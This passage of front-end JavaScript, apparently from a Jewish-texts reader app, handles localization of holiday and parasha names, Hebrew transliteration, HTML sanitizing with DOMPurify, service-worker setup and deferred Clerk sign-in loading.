            return localized;
        }

        function getShelfDisplayLabel(item) {
            const fallback = String(item?.label || item?.value || '').trim();
            if (!fallback) return fallback;
            if (!isHebrewMode()) {
                if (!otherLanguage()) return fallback;
                const kind = String(item?.type || '').trim();
                if (kind === 'prayer') return getPrayerDisplayName(fallback);
                if (kind === 'community') return getCommunityDisplayName(fallback);
                if (kind === 'text') return localizeCommentaryReferenceLabel(fallback);
                if (kind === 'siddur') {
                    return String(item.labelEn || fallback).split(' · ')
                        .map((part) => (part === 'Siddur' ? t('shell.siddur') : localizeReferenceOther(part)))
                        .join(' · ');
                }
                return ownNameOr(fallback);
            }

            const type = String(item?.type || '').trim();
            if (type === 'siddur' && item.labelEn) {
                return String(item.labelEn).split(' · ')
                    .map((part) => (part === 'Siddur' ? t('shell.siddur') : (ownBookName(part, 'he') || part)))
                    .join(' · ');
            }
            if (type === 'prayer') {
                return getPrayerDisplayName(fallback);
            }
            if (type === 'community') {
                return getCommunityDisplayName(fallback);
            }
            if (type === 'text') {
                return localizeCommentaryReferenceLabel(fallback)
                    || localizeReferenceLabel(fallback)
                    || localizeLooseHebrewPhrase(fallback)
                    || fallback;
            }

            return getHebrewStaticLabel(fallback) || localizeLooseHebrewPhrase(fallback) || fallback;
        }

        // Placeholders the page ships in English until the API answers
        // (data-fallback-name="<English name>"): worded in the language on
        // screen, so an unreachable API doesn't leave them English.
        function localizeFallbackNames(lang) {
            document.querySelectorAll('[data-fallback-name]').forEach((el) => {
                const english = el.dataset.fallbackName;
                const own = lang === 'en' ? null : window.ShelahI18n.name(lang, english);
                el.textContent = own || english;
            });
        }

        function applyStaticHebrewFallbackTranslations(lang = getCurrentLanguage()) {
            const selectors = [
                '.navigator-pane summary',
                '.navigator-pane button',
                '#textsMenuModal .space-y-2 > button',
                '#readerLayoutSelect option',
                '.source-title span',
                '.source-link',
            ];

            document.querySelectorAll(selectors.join(',')).forEach((el) => {
                if (!el) return;
                if (el.childElementCount > 0 && el.tagName !== 'OPTION') return;

                const englishLabel = String(el.dataset.en || el.textContent || '').replace(/\s+/g, ' ').trim();
                if (!englishLabel) return;

                const hebrewLabel = getHebrewStaticLabel(englishLabel)
                    || (lang === 'he' ? localizeLooseHebrewPhrase(englishLabel) : null);
                const hasHebrew = Boolean(hebrewLabel) && hebrewLabel !== englishLabel;
                // Another language's spelling, unless the page already
                // carries one (lang_attrs / name_attrs).
                const ownLabel = lang !== 'en' && lang !== 'he' && el.dataset[lang] === undefined
                    ? window.ShelahI18n.name(lang, englishLabel)
                    : null;
                if (!hasHebrew && !ownLabel) return;

                if (!el.dataset.en) {
                    el.dataset.en = englishLabel;
                }
                if (hasHebrew) el.dataset.he = hebrewLabel;
                if (ownLabel) el.dataset[lang] = ownLabel;
                el.textContent = el.dataset[lang] || el.dataset.en;
            });

            if (settingsMenuBtn) {
                const settingsLabel = window.ShelahI18n.translate(lang, 'shell.open_settings_menu');
                settingsMenuBtn.title = settingsLabel;
                settingsMenuBtn.setAttribute('aria-label', settingsLabel);
            }
        }

        function translateCategoryToken(token) {
            if (!isHebrewMode()) return ownNameOr(token);
            return CATEGORY_HE_MAP[token] || ownBookName(token, 'he') || token;
        }

        function translateCategoryPath(path) {
            const text = String(path || '').trim();
            if (!text || (!isHebrewMode() && !otherLanguage())) return text;
            const parts = text.split(/[>›]/).map(part => part.trim()).filter(Boolean);
            if (!parts.length) return translateCategoryToken(text);
            return parts.map(translateCategoryToken).join(' › ');
        }

        function translateSuggestionSubtitle(subtitle, type) {
            if (!isHebrewMode()) return otherLanguage() ? (ownName(subtitle) || translateCategoryPath(subtitle || '')) : (subtitle || '');

            if (type === 'ask') return 'סינתזת בינה מלאכותית';
            if (type === 'community' && (!subtitle || subtitle.toLowerCase().includes('community'))) {
                return 'מנהגי קהילה';
            }
            if (type === 'prayer' && (!subtitle || subtitle.toLowerCase().includes('liturgy'))) {
                return 'ליטורגיה מספריא';
            }

            return translateCategoryPath(subtitle || '');
        }

        // Special Shabbatot named for their maftir/haftarah rather than the weekly
        // parasha (e.g. "Shabbat Shuva"); must run before the generic Shabbat
        // replacement below or the English suffix is stranded after "שבת ".
        const SPECIAL_SHABBAT_HE_MAP = {
            'Shabbat Chazon': 'שבת חזון',
            'Shabbat HaChodesh': 'שבת החודש',
            'Shabbat HaGadol': 'שבת הגדול',
            'Shabbat Nachamu': 'שבת נחמו',
            'Shabbat Parah': 'שבת פרה',
            'Shabbat Shekalim': 'שבת שקלים',
            'Shabbat Shirah': 'שבת שירה',
            'Shabbat Shuva': 'שבת שובה',
            'Shabbat Zachor': 'שבת זכור',
        };

        const HOLIDAY_MONTH_HE_MAP = {
            'Nisan': 'ניסן', 'Iyyar': 'אייר', 'Iyar': 'אייר', 'Sivan': 'סיוון', 'Tamuz': 'תמוז',
            'Av': 'אב', 'Elul': 'אלול', 'Tishrei': 'תשרי', 'Cheshvan': 'חשוון', 'Kislev': 'כסלו',
            'Tevet': 'טבת', 'Sh[’\']vat': 'שבט', 'Shevat': 'שבט', 'Adar': 'אדר',
        };

        // Mode-independent core of translateHolidayName(), split out so callers
        // that need a Hebrew name to *cache* (e.g. the parasha quick-link's
        // data-he attribute, read back after a later language toggle) can force
        // the translation regardless of the UI language active right now.
        function holidayNameToHebrew(name) {
            const raw = String(name || '').trim();
            if (!raw) return raw;
            const direct = HOLIDAY_HE_MAP[raw];
            if (direct) return direct;

            let result = raw;
            Object.entries(SPECIAL_SHABBAT_HE_MAP).forEach(([en, he]) => {
                result = result.replace(new RegExp(en, 'gi'), he);
            });

            result = result
                .replace(/Parashat\s+([a-z’'-]+(?:\s+[a-z’'-]+)*)(?=\s*$)/i, (_m, names) => {
                    const clean = (s) => s.trim().replaceAll(/[’']/g, '');
                    const whole = PARASHA_HE_MAP[clean(names)];
                    if (whole) return `פרשת ${whole}`;
                    const he = names.split('-')
                        .map((part) => PARASHA_HE_MAP[clean(part)] || part.trim())
                        .join('-');
                    return `פרשת ${he}`;
                })
                .replace(/Mevarchim\s+Chodesh/gi, 'מברכים חודש')
                .replace(/Rosh\s+Chodesh/gi, 'ראש חודש')
                .replace(/Chol\s+HaMoed/gi, 'חול המועד')
                .replace(/Shmini\s+Atzeret/gi, 'שמיני עצרת')
                .replace(/Simchat\s+Torah/gi, 'שמחת תורה')
                .replace(/Pesach\s+Sheni/gi, 'פסח שני')
                .replace(/Pesach|Passover/gi, 'פסח')
                .replace(/Sukkot/gi, 'סוכות')
                .replace(/Shavuot/gi, 'שבועות')
                .replace(/Shushan\s+Purim/gi, 'שושן פורים')
                .replace(/Purim/gi, 'פורים')
                .replace(/Hanukkah|Chanukah/gi, 'חנוכה')
                .replace(/Yom\s+Kippur/gi, 'יום כיפור')
                .replace(/Rosh\s+Hashan(?:ah|a)/gi, 'ראש השנה')
                .replace(/Tish[’']?a\s+B[’']Av|Tisha\s+B[’']?Av/gi, 'תשעה באב')
                .replace(/Tu\s+BiShvat/gi, 'ט״ו בשבט')
                .replace(/Tu\s+B[’']Av/gi, 'ט״ו באב')
                .replace(/Ta[’']anit\s+Bechorot/gi, 'תענית בכורות')
                .replace(/Ta[’']anit\s+Esther/gi, 'תענית אסתר')
                .replace(/Asara\s+B[’']Tevet/gi, 'עשרה בטבת')
                .replace(/Tzom\s+Gedaliah/gi, 'צום גדליה')
                .replace(/Tzom\s+Tam+uz/gi, 'צום תמוז')
                .replace(/Yom\s+HaAtzma[’']?ut/gi, 'יום העצמאות')
                .replace(/Yom\s+HaZikaron/gi, 'יום הזיכרון')
                .replace(/Yom\s+HaShoah/gi, 'יום השואה')
                .replace(/Yom\s+HaAliyah/gi, 'יום העלייה')
                .replace(/Yom\s+Yerushalayim/gi, 'יום ירושלים')
                .replace(/LaBehemot/gi, 'לבהמות')
                .replace(/Lag\s+BaOmer/gi, 'ל״ג בעומר')
                .replace(/\bKatan\b/gi, 'קטן')
                .replace(/Hoshana\s+Raba/gi, 'הושענא רבה')
                .replace(/Leil\s+Selichot/gi, 'ליל סליחות')
                .replace(/Chag\s+HaBanot/gi, 'חג הבנות')
                .replace(/\bSigd\b/gi, 'סיגד')
                .replace(/\bErev\s+/gi, 'ערב ')
                .replace(/Shabbat/gi, 'שבת');

            Object.entries(HOLIDAY_MONTH_HE_MAP).forEach(([en, he]) => {
                result = result.replace(new RegExp(String.raw`\b${en}\b`, 'g'), he);
            });

            // Hebcal's day numbering and counts ("Sukkot III (CH''M)",
            // "Chanukah: 3 Candles", "Rosh Hashana 5787"): left in Latin, an
            // RTL line also moved them to the wrong end ("II ראש השנה").
            const ROMAN = { I: 1, II: 2, III: 3, IV: 4, V: 5, VI: 6, VII: 7, VIII: 8 };
            result = result
                .replace(/\(CH[’'"]{1,2}M\)/gi, '(חוה״מ)')
                .replace(/:\s*(\d+)\s+Candles?\b/gi, (_m, n) => (Number(n) === 1 ? ': נר ראשון' : `: ${hebrewNumber(n)} נרות`))
                .replace(/:\s*(\d+)(?:st|nd|rd|th)\s+Day\b/gi, (_m, n) => `: יום ${hebrewNumber(n)}`)
                .replace(/([\u0590-\u05FF]\s)(VIII|VII|VI|IV|V|III|II|I)\b/g, (_m, lead, numeral) => `${lead}${hebrewNumber(ROMAN[numeral])}`)
                .replace(/\b(5\d{3})\b/g, (_m, year) => hebrewNumber(year));

            return result;
        }

        // Every English phrase a Hebcal title is built from, longest first, as
        // one alternation so a phrase is replaced once and its translation is
        // never matched again.
        let holidayPhraseRe = null;
        function holidayPhrasePattern() {
            if (holidayPhraseRe) return holidayPhraseRe;
            const phrases = [...new Set([
                ...Object.keys(HOLIDAY_HE_MAP), ...Object.keys(SPECIAL_SHABBAT_HE_MAP),
                ...Object.keys(window.ShelahHebrewRef?.HEBREW_MONTHS || {}),
                'Parashat HaShavua', 'Mevarchim Chodesh', 'Rosh Chodesh', 'Chol HaMoed', 'Shmini Atzeret',
                'Pesach Sheni', 'Shushan Purim', 'Purim Katan', 'Rosh Hashana LaBehemot', 'Rosh Hashana',
                "Tish'a B'Av", "Tu B'Av", "Ta'anit Bechorot", "Ta'anit Esther", "Asara B'Tevet", 'Tzom Gedaliah',
                'Tzom Tammuz', "Yom HaAtzma'ut", 'Yom HaZikaron', 'Yom HaAliyah', 'Hoshana Raba', 'Leil Selichot',
                'Chag HaBanot', 'Sigd', 'Erev', 'Shabbat Mevarchim', 'Shabbat Rosh Chodesh', 'Shabbat Chol HaMoed',
                'Elul', 'Shevat', 'Nisan', 'Iyyar', ...Object.keys(HEBREW_MONTH_ALIASES),
            ])].sort((x, y) => y.length - x.length);
            const escaped = phrases.map((phrase) => phrase.replaceAll(/[.*+?^${}()|[\]\\]/g, String.raw`\$&`));
            holidayPhraseRe = new RegExp(`(^|[^A-Za-z'])(${escaped.join('|')})(?![A-Za-z'])`, 'g');
            return holidayPhraseRe;
        }

        function parashaNamesOther(names) {
            const whole = ownName(names.trim());
            if (whole) return whole;
            return names.split('-').map((part) => ownName(part.trim()) || part.trim()).join('-');
        }

        // Other spellings of a Hebrew month (Hebcal's "Sh'vat", pyluach's
        // "Teves", Intl's "Heshvan") -> the spelling names.json is keyed by.
        const HEBREW_MONTH_ALIASES = {
            "Sh'vat": 'Shevat', Shvat: 'Shevat', Teves: 'Tevet', Tishri: 'Tishrei', Heshvan: 'Cheshvan',
            Nissan: 'Nisan', Iyar: 'Iyyar', Tamuz: 'Tammuz', 'Adar 1': 'Adar I', 'Adar 2': 'Adar II',
        };

        // A month's own spelling in the language on screen, or null.
        function ownMonthName(month) {
            return ownName(month) || ownName(HEBREW_MONTH_ALIASES[month] || '');
        }

        // A Hebcal title ("Chanukah: 3 Candles", "Parashat Vayeshev",
        // "Rosh Chodesh Tevet", "Sukkot III (CH''M)") in another language.
        function holidayNameToOther(name) {
            // A leading emoji (the calendar's category mark) stays in front.
            const text = String(name || '').trim().replaceAll('’', "'");
            const firstLetter = text.search(/[A-Za-z]/);
            const prefix = firstLetter < 0 ? text : text.slice(0, firstLetter);
            const raw = firstLetter < 0 ? '' : text.slice(firstLetter);
            if (!raw) return prefix;
            const direct = ownName(raw);
            if (direct) return `${prefix}${direct}`;

            const parashat = /^Parashat\s+/i.exec(raw);
            let result = parashat
                ? `${ownName('Parashat') || 'Parashat'} ${parashaNamesOther(raw.slice(parashat[0].length))}`
                : raw;
            result = result
                .replace(/\(CH'{1,2}M\)/gi, (m) => (ownName('Chol HaMoed') ? `(${ownName('Chol HaMoed')})` : m))
                .replace(/:\s*1\s+Candle\b/i, (m) => (ownName('tpl_candle_first') ? `: ${ownName('tpl_candle_first')}` : m))
                .replace(/:\s*(\d+)\s+Candles\b/i, (m, n) => (ownTemplate('tpl_candles', n) ? `: ${ownTemplate('tpl_candles', n)}` : m))
                .replace(/:\s*(\d+)(?:st|nd|rd|th)\s+Day\b/i, (m, n) => (ownTemplate('tpl_day', n) ? `: ${ownTemplate('tpl_day', n)}` : m));
            if (/^Parashat\s/i.test(raw)) return `${prefix}${result}`;
            return prefix + result.replace(holidayPhrasePattern(), (whole, lead, phrase) => {
                const own = ownMonthName(phrase);
                return own ? `${lead}${own}` : whole;
            });
        }

        function translateHolidayName(name) {
            const raw = String(name || '').trim();
            if (!raw) return raw;
            if (!isHebrewMode()) return otherLanguage() ? holidayNameToOther(raw) : raw;
            return holidayNameToHebrew(raw);
        }

        function formatOmerLabel(meta) {
            if (!meta?.omer_day) return '--';
            if (!isHebrewMode()) return ownTemplate('tpl_omer', meta.omer_day) || meta.omer_label || `Day ${meta.omer_day} of 49`;
            return `יום ${meta.omer_day} לעומר`;
        }

        function formatWeeklyShabbatLabel(meta) {
            const raw = String(meta?.weekly_shabbat_parasha || '').trim();
            if (!raw) return '--';
            if (!isHebrewMode()) {
                const shabbat = ownName('Shabbat') || 'Shabbat';
                return `${shabbat} ${otherLanguage() ? parashaNamesOther(raw.replaceAll('–', '-')) : raw}`;
            }
            const parts = raw.split(/[-–]/).map((part) => part.trim()).filter(Boolean);
            const he = parts.length
                ? parts.map((part) => PARASHA_HE_MAP[part] || part).join('-')
                : (PARASHA_HE_MAP[raw] || raw);
            return `שבת ${he}`;
        }

        function translateShabbatWarning(message) {
            const raw = String(message || '').trim();
            if (!raw || getCurrentLanguage() === 'en') return raw;
            if (raw.includes('Shabbat is approaching')) return t('shell.shabbat_is_approaching');
            return raw;
        }

        function escapeHtml(text) {
            return (text || '')
                .replaceAll('&', '&amp;')
                .replaceAll('<', '&lt;')
                .replaceAll('>', '&gt;')
                .replaceAll('"', '&quot;')
                .replaceAll("'", '&#39;');
        }

        // static/js/zmanim.js's installZmanim()/refreshZmanimDisplay()/
        // fetchZmanimAPI() take these seven functions
        // as an explicit deps object instead of reaching for window.* inside
        // the module -- this is the one place that builds it for the two
        // call sites that still live in this inline script (toggleLanguage's
        // re-render on language switch, searchByCity's new-location fetch).
        function buildZmanimDeps() {
            return {
                t,
                isHebrewMode,
                translateHolidayName,
                formatOmerLabel,
                formatWeeklyShabbatLabel,
                translateShabbatWarning,
                escapeHtml,
                setHebrewDate: setLocationHebrewDate,
            };
        }

        // Security audit P3: escapeHtml() blocks attribute breakout (quotes/
        // angle brackets) but not a javascript:/data: URI scheme -- neither
        // contains an HTML-special character, so they pass through
        // untouched and would render as a live, clickable, script-executing
        // href. Allowlists http(s) before a value is ever used as an href.
        function safeHref(url) {
            const value = String(url || '').trim();
            return /^https?:\/\//i.test(value) ? escapeHtml(value) : '#';
        }

        function decodeHtmlEntities(text) {
            const parser = document.createElement('textarea');
            parser.innerHTML = String(text || '');
            return parser.value;
        }

        function normalizeDisplayText(text = '') {
            const withoutFootnotes = String(text)
                // Remove superscript markers and adjacent footnote blocks to avoid noisy inline translation artifacts.
                .replace(/<sup[^>]*>[\s\S]*?<\/sup>\s*<(?:i|span|small)[^>]*>[\s\S]*?<\/(?:i|span|small)>/gi, ' ')
                .replace(/<(?:i|span|small)[^>]*class=["'][^"']*footnote[^"']*["'][^>]*>[\s\S]*?<\/(?:i|span|small)>/gi, ' ')
                .replace(/<sup[^>]*>[\s\S]*?<\/sup>/gi, ' ');

            const withoutTags = withoutFootnotes
                .replace(/<br\s*\/?>/gi, '\n')
                .replace(/<[^<>]*>/g, ' ');

            return decodeHtmlEntities(withoutTags)
                .replaceAll('\u00a0', ' ')
                .replace(/&nbsp;/gi, ' ')
                .replace(/&thinsp;/gi, ' ')
                .replace(/[ \t]+/g, ' ')
                .replace(/\s+/g, newlineIfAny)
                .replace(/\n{3,}/g, '\n\n')
                .trim();
        }

        // Same cleanup as normalizeDisplayText() (footnote stripping, <br> to
        // newline, entity decoding, whitespace collapsing) but keeps Sefaria's
        // <b>/<strong>/<i>/<em> emphasis markup as literal substrings instead
        // of stripping every tag. Used by callers that store "normalized but
        // unescaped" text for reuse across multiple render passes -- e.g.
        // displayPrayer's paragraphPairs -- so escapeDisplayTextPreservingEmphasis()
        // can render that emphasis later instead of it already being gone.
        function normalizeDisplayTextPreservingEmphasis(text = '') {
            const withoutFootnotes = String(text)
                .replace(/<sup[^>]*>[\s\S]*?<\/sup>\s*<(?:i|span|small)[^>]*>[\s\S]*?<\/(?:i|span|small)>/gi, ' ')
                .replace(/<(?:i|span|small)[^>]*class=["'][^"']*footnote[^"']*["'][^>]*>[\s\S]*?<\/(?:i|span|small)>/gi, ' ')
                .replace(/<sup[^>]*>[\s\S]*?<\/sup>/gi, ' ');

            const withoutTags = withoutFootnotes
                .replace(/<br\s*\/?>/gi, '\n')
                // "small" preserved alongside b/strong/i/em: Sefaria wraps
                // siddur rubrics/instructions in <b><small>...</small></b>,
                // and stripping the <small> here (before it ever reaches
                // escapeDisplayTextPreservingEmphasis's DOMPurify pass)
                // made rubric text visually identical to ordinary bolded
                // prayer text -- no non-color way to style it distinctly.
                .replace(/<(?!\/?(?:b|strong|i|em|small)(?:[\s>]|$))[^<>]*>/gi, ' ');

            return decodeHtmlEntities(withoutTags)
                .replaceAll('\u00A0', ' ')
                .replace(/&nbsp;/gi, ' ')
                .replace(/&thinsp;/gi, ' ')
                .replace(/[ \t]+/g, ' ')
                .replace(/\s+/g, newlineIfAny)
                .replace(/\n{3,}/g, '\n\n')
                .trim();
        }

        // Sefaria liturgy text (e.g. rubric/instruction emphasis in the
        // siddur, or a commentary's bolded/italicized lead words) legitimately
        // wraps text in <b>/<strong>/<i>/<em> in both the he and en fields --
        // normalizeDisplayText()'s catch-all tag strip is correct for its
        // plain-text call sites (bookmarks, aria-labels, transliteration
        // input) but loses that real formatting for HTML display. This
        // variant runs the same footnote-stripping, then hands off to
        // DOMPurify with a four-tag allowlist rather than hand-rolling tag
        // preservation with regex: DOMPurify parses a real DOM (so an
        // attribute-bearing or unbalanced tag -- e.g. a stray "<b onclick=...>"
        // -- can't leave a dangling closing tag or slip through unescaped the
        // way a regex placeholder swap could) and its output is already safe
        // to insert via innerHTML, matching how renderAnswerMarkdown() already
        // uses DOMPurify for the AI-answer pipeline.
        const DISPLAY_SAFE_TAGS = ['b', 'strong', 'i', 'em', 'small'];
        const INLINE_TAG_RE = /<\/?(?:b|big|small|strong|i|em|u|span|sub|sup|a)(?:\s[^<>]*)?>/gi;

        function escapeDisplayTextPreservingEmphasis(text = '') {
            const withoutFootnotes = String(text || '')
                .replace(/<sup[^>]*>[\s\S]*?<\/sup>\s*<(?:i|span|small)[^>]*>[\s\S]*?<\/(?:i|span|small)>/gi, ' ')
                .replace(/<(?:i|span|small)[^>]*class=["'][^"']*footnote[^"']*["'][^>]*>[\s\S]*?<\/(?:i|span|small)>/gi, ' ')
                .replace(/<sup[^>]*>[\s\S]*?<\/sup>/gi, ' ');

            const withBreaksAsNewlines = withoutFootnotes.replace(/<br\s*\/?>/gi, '\n');

            // Reader text wants DOMPurify for its emphasis tags; start the
            // load now so later rows have it.
            if (!window.DOMPurify) void window.ShelahLibs?.load('dompurify');
            const sanitized = (window.DOMPurify && typeof window.DOMPurify.sanitize === 'function')
                ? DOMPurify.sanitize(withBreaksAsNewlines, { ALLOWED_TAGS: DISPLAY_SAFE_TAGS, ALLOWED_ATTR: [] })
                // Without DOMPurify (it loads lazily, so the first reader
                // render often runs before it), decode entities before
                // escaping: escaping first turned Sefaria's "&nbsp;" and
                // "&thinsp;" into visible "&amp;nbsp;" text.
                // Inline tags go with no space (Sefaria's <big> first letter
                // is part of its word); any other tag still parts words.
                : escapeHtml(decodeHtmlEntities(withBreaksAsNewlines
                    .replace(INLINE_TAG_RE, '')
                    .replace(/<[^<>]*>/g, ' ')));

            return sanitized
                .replaceAll('\u00A0', ' ')
                .replace(/&nbsp;/gi, ' ')
                .replace(/&thinsp;/gi, ' ')
                .replace(/[ \t]+/g, ' ')
                .replace(/\s+/g, newlineIfAny)
                .replace(/\n{3,}/g, '\n\n')
                .trim();
        }

        const INPUT_HIDDEN_UNICODE_RE = /[\u0000-\u001F\u007F-\u009F\u200B-\u200F\u202A-\u202E\u2060-\u206F\uFEFF]/g;
        const INPUT_SYSTEM_META_RE = /[`$<>\\|{}]/g;

        function sanitizeQuestionInput(rawValue) {
            return String(rawValue || '')
                .replace(INPUT_HIDDEN_UNICODE_RE, '')
                .replace(INPUT_SYSTEM_META_RE, ' ')
                .replace(/\s+/g, ' ')
                .trim()
                .slice(0, 1200);
        }

        function debounce(fn, delay = 180) {
            let timer = null;
            return (...args) => {
                if (timer) clearTimeout(timer);
                timer = setTimeout(() => fn(...args), delay);
            };
        }

        // Markup this script builds is not in the server-rendered page the inlined
        // critical CSS was extracted from, so it waits for the full stylesheet
        // (window.ShelahStyles, set in index.html's head) instead of showing
        // unstyled for the moment the bundle is still on its way.
        function afterStyles(fn) {
            const styles = window.ShelahStyles;
            if (!styles || styles.done) return fn();
            return styles.ready.then(fn);
        }

        function queueBackgroundTask(task, timeout = 1200) {
            if (typeof task !== 'function') return;
            const run = () => {
                try {
                    void afterStyles(task);
                } catch {
                    // Keep background scheduling resilient.
                }
            };
            if ('requestIdleCallback' in window) {
                window.requestIdleCallback(run, { timeout });
                return;
            }

            setTimeout(run, 0);
        }

        const debouncedPushPrefsToServer = debounce(() => {
            void pushPrefsToServer();
        }, 700);

        function normalizeMetadataFilters(raw = {}) {
            return {
                era: String(raw.era || '').trim(),
                author: String(raw.author || '').trim(),
                category: String(raw.category || '').trim(),
                geography: String(raw.geography || '').trim(),
                nusach: String(raw.nusach || '').trim(),
            };
        }

        function appendMetadataFilters(params) {
            const metadata = normalizeMetadataFilters(appState.prefs.metadataFilters || {});
            Object.entries(metadata).forEach(([key, value]) => {
                if (value) {
                    params.set(key, value);
                }
            });
            return params;
        }

        const HEBREW_CANTILLATION_RE = /[\u0591-\u05AF]/g;
        const HEBREW_VOWELS_RE = /[\u05B0-\u05BC\u05C1\u05C2\u05C7]/g;
        const HEBREW_CLUSTER_RE = /[\u05D0-\u05EA][\u0591-\u05C7]*/g;

        const HEBREW_BASE_CONSONANT_MAP = {
            'א': '', 'ב': 'v', 'ג': 'g', 'ד': 'd', 'ה': 'h',
            'ו': 'v', 'ז': 'z', 'ח': 'ch', 'ט': 't', 'י': 'y',
            'כ': 'kh', 'ך': 'kh', 'ל': 'l', 'מ': 'm', 'ם': 'm',
            'נ': 'n', 'ן': 'n', 'ס': 's', 'ע': '', 'פ': 'f',
            'ף': 'f', 'צ': 'tz', 'ץ': 'tz', 'ק': 'k', 'ר': 'r',
            'ש': 'sh', 'ת': 't',
        };

        const HEBREW_VOWEL_LATIN_MAP = {
            '\u05B0': 'e', // sheva
            '\u05B1': 'e', // hataf segol
            '\u05B2': 'a', // hataf patah
            '\u05B3': 'o', // hataf qamatz
            '\u05B4': 'i', // hiriq
            '\u05B5': 'e', // tzere
            '\u05B6': 'e', // segol
            '\u05B7': 'a', // patah
            '\u05B8': 'a', // qamatz
            '\u05B9': 'o', // holam
            '\u05BB': 'u', // qubuts
            '\u05C7': 'a', // qamatz qatan fallback
        };

        function applyHebrewDisplaySettings(text = '') {
            let value = String(text || '');
            if (!appState.prefs.showCantillation) {
                value = value.replace(HEBREW_CANTILLATION_RE, '');
            }
            if (!appState.prefs.showVowels) {
                value = value.replace(HEBREW_VOWELS_RE, '');
            }
            return value;
        }

        function getTranslitConsonant(letter, marks) {
            const hasDagesh = marks.includes('\u05BC');

            if (letter === 'ב') return hasDagesh ? 'b' : 'v';
            if (letter === 'כ' || letter === 'ך') return hasDagesh ? 'k' : 'kh';
            if (letter === 'פ' || letter === 'ף') return hasDagesh ? 'p' : 'f';
            if (letter === 'ש') return marks.includes('\u05C2') ? 's' : 'sh';
            if (letter === 'ו') {
                if (hasDagesh || marks.includes('\u05B9') || marks.includes('\u05BB')) {
                    return '';
                }
                return 'v';
            }

            return HEBREW_BASE_CONSONANT_MAP[letter] || '';
        }

        function getTranslitVowel(marks) {
            for (const mark of marks) {
                if (HEBREW_VOWEL_LATIN_MAP[mark]) {
                    return HEBREW_VOWEL_LATIN_MAP[mark];
                }
            }
            return '';
        }

        function transliterateHebrewText(text = '') {
            const source = String(text || '').replace(HEBREW_CANTILLATION_RE, '');
            const transliterated = source.replace(HEBREW_CLUSTER_RE, (cluster) => {
                const letter = cluster.charAt(0);
                const marks = cluster.slice(1);
                const consonant = getTranslitConsonant(letter, marks);
                const vowel = getTranslitVowel(marks);

                if (!consonant && !vowel) return '';
                if (!consonant) return vowel;
                return `${consonant}${vowel}`;
            });

            return transliterated
                .replaceAll('׳', "'")
                .replaceAll('״', '"')
                .replace(/\s+/g, ' ')
                .trim();
        }

        function transliterationMarkup(rawHebrew) {
            if (!appState.prefs.transliteration) return '';
            const plain = normalizeDisplayText(rawHebrew || '');
            if (!plain) return '';
            if (!/[\u05D0-\u05EA]/.test(plain)) return '';
            const transliterated = escapeHtml(transliterateHebrewText(plain));
            return `<p class="segment-translit mt-2 text-sm text-slate-500 italic">${transliterated}</p>`;
        }

        function appendDevtoolsLog(entry) {
            if (!devtoolsLog) return;
            const timestamp = new Date().toLocaleTimeString();
            devtoolsLog.textContent = `[${timestamp}] ${entry}\n${devtoolsLog.textContent}`.slice(0, 9000);
        }

        function logReliability(eventName, details = null) {
            const payload = details ? `${eventName} ${JSON.stringify(details)}` : eventName;
            console.info('[Reliability]', payload);
            appendDevtoolsLog(payload);
        }

        async function registerServiceWorker() {
            if (!('serviceWorker' in navigator)) return;
            try {
                const migrationKey = 'shelah-sw-v3-migrated';
                if (localStorage.getItem(migrationKey) !== 'true') {
                    try {
                        const registrations = await navigator.serviceWorker.getRegistrations();
                        await Promise.all(registrations.map((registration) => registration.unregister()));

                        if ('caches' in window) {
                            const cacheKeys = await caches.keys();
                            await Promise.all(
                                cacheKeys
                                    .filter((key) => key.startsWith('shelah-cache-'))
                                    .map((key) => caches.delete(key))
                            );
                        }
                    } catch {
                        // Continue with registration even if migration cleanup fails.
                    }

                    localStorage.setItem(migrationKey, 'true');
                }

                await navigator.serviceWorker.register('/service-worker.js?swv=3', { updateViaCache: 'none' });
                logReliability('service-worker-registered');
                const { active } = await navigator.serviceWorker.ready;
                active?.postMessage({
                    type: 'CACHE_ASSETS',
                    urls: performance.getEntriesByType('resource').map((entry) => entry.name),
                });
            } catch (/** @type {any} */ error) {
                logReliability('service-worker-register-failed', { message: error.message });
            }
        }

        function isClerkConfigured() {
            return Boolean(window.APP_CLERK?.publishableKey);
        }

        // Clerk's SDK (~85 KB, plus two requests of its own) comes from
        // window.ShelahLibs (index.html's head). It starts early for a visit
        // that may be signed in -- Clerk's own cookie says a session exists
        // (html.auth-likely-in), or the link names something that needs an
        // identity -- and otherwise only when someone signs in, signs up or
        // opens the account modal: with no Clerk cookie nobody is signed in,
        // so there is nothing for it to report before then. clerkStart is that
        // one start (a promise of whether Clerk is up); clerkLoaded settles
        // once Clerk.load() has (true) or never will (false).
        let clerkStart = null;
        let clerkFailed = false;
        /** @type {(loaded?: boolean) => void} */
        let settleClerkLoaded = () => {};
        const clerkLoaded = new Promise((resolve) => { settleClerkLoaded = resolve; });

        function clerkNeededAtLoad() {
            if (document.documentElement.classList.contains('auth-likely-in')) return true;
            const route = window.ShelahRouter?.readRoute() || {};
            return Boolean(route.auth || route.chat || route.history || route.conversation || route.a);
        }

        // Neither the SDK script nor Clerk.load() has a timeout of its own. If
        // they stall, the auth slot stops waiting after this long and shows
        // Sign In instead of staying blank; a late load still corrects it.
        let clerkStallMs = 8000;

        function showSignInWhileClerkStalls() {
            if (!authControls?.hasAttribute('aria-busy')) return;
            signInBtn?.classList.remove('hidden');
            userProfileMenuContainer?.classList.add('hidden');
            settleAuthSlot();
        }

        function ensureClerk() {
            if (!isClerkConfigured()) return Promise.resolve(false);
            if (!clerkStart) {
                clerkStart = (async () => {
                    const stall = setTimeout(showSignInWhileClerkStalls, clerkStallMs);
                    try {
                        if (!window.Clerk && window.ShelahLibs) await window.ShelahLibs.load('clerk');
                        await initClerkAuth();
                    } finally {
                        clearTimeout(stall);
                    }
                    clerkFailed = !window.Clerk?.loaded;
                    if (clerkFailed) clerkStart = null; // the next sign-in click tries again
                    return !clerkFailed;
                })();
            }
            return clerkStart;
        }

        // The account modal the URL names (router.js `auth`: /signin,
        // /profile, /settings, or the same word after a view).
        function currentAuthPage() {
            return window.ShelahRouter?.readRoute().auth || '';
        }

        // The auth slot's content fades in once its state is known (it was
        // held invisible at its likely size, style.css #authControls). `hide`:
        // sign-in turned out to be unavailable.
        function settleAuthSlot({ hide = false } = {}) {
            if (!authControls) return;
            if (hide) {
                authControls.classList.add('hidden');
                authControls.classList.remove('flex');
            }
            authControls.removeAttribute('aria-busy');
        }

        async function showSignedInAuthUi(displayName, userId) {
            authControls.style.display = 'flex';
            signInBtn?.classList.add('hidden');
            userProfileMenuContainer?.classList.remove('hidden');
            if (userProfileMenuLabel) {
                userProfileMenuLabel.textContent = displayName || 'Signed in';
            }
